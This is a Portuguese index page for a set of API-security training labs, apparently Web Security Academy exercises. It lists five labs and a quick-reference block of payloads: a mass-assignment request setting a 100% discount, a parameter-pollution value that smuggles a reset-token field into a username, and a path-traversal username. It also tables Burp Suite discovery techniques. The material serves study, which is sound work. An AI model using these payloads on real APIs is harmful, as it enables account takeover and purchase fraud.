# API Testing — Índice de Labs

APIs são a espinha dorsal das aplicações modernas. Vulnerabilidades incluem endpoints não documentados, métodos HTTP não autorizados, mass assignment e poluição de parâmetros server-side.

| # | Arquivo | Nome | Nível | Tipo |
|---|---------|------|-------|------|
| 01 | [lab-01-exploiting-api-documentation.md](lab-01-exploiting-api-documentation.md) | Exploiting an API Endpoint Using Documentation | Apprentice | Documentação exposta / DELETE não autorizado |
| 02 | [lab-02-unused-api-endpoint-price.md](lab-02-unused-api-endpoint-price.md) | Finding and Exploiting an Unused API Endpoint | Practitioner | Método PATCH não exposto / preço |
| 03 | [lab-03-mass-assignment-discount.md](lab-03-mass-assignment-discount.md) | Exploiting a Mass Assignment Vulnerability | Practitioner | Parâmetro oculto `chosen_discount` |
| 04 | [lab-04-sspp-query-string.md](lab-04-sspp-query-string.md) | SSPP in a Query String | Practitioner | Injeção de `&field=reset_token` |
| 05 | [lab-05-sspp-rest-url-path-traversal.md](lab-05-sspp-rest-url-path-traversal.md) | SSPP in a REST URL | Practitioner | Path traversal `foobar/../administrator` |

## Payloads de Referência Rápida

```
# Descoberta de endpoints de documentação
GET /api
GET /swagger/index.html
GET /openapi.json

# Descoberta de métodos HTTP
OPTIONS /api/products/1/price → revela Allow: GET, PATCH

# Mass assignment — campo oculto
GET /api/checkout → revela campo chosen_discount
POST /api/checkout → {"chosen_discount": {"percentage": 100}, "chosen_products": [...]}

# Server-side parameter pollution — query string
username=administrator%26field=reset_token%23

# Server-side parameter pollution — REST URL
username=foobar/../administrator
```

## Técnicas de Descoberta

| Técnica | Ferramenta | O que encontra |
|---|---|---|
| Documentação exposta | Burp Proxy / Repeater | Endpoints, parâmetros, schemas |
| Fuzzing de métodos | Burp Intruder + "HTTP verbs" | Verbos não documentados |
| Param Miner BApp | Burp Suite | 65.536 nomes de parâmetros |
| JS Link Finder BApp | Burp Suite | Endpoints em arquivos JavaScript |
| Content Discovery | Burp Suite | Conteúdo não vinculado na UI |
| Comparar GET/POST | Manual | Campos de mass assignment |
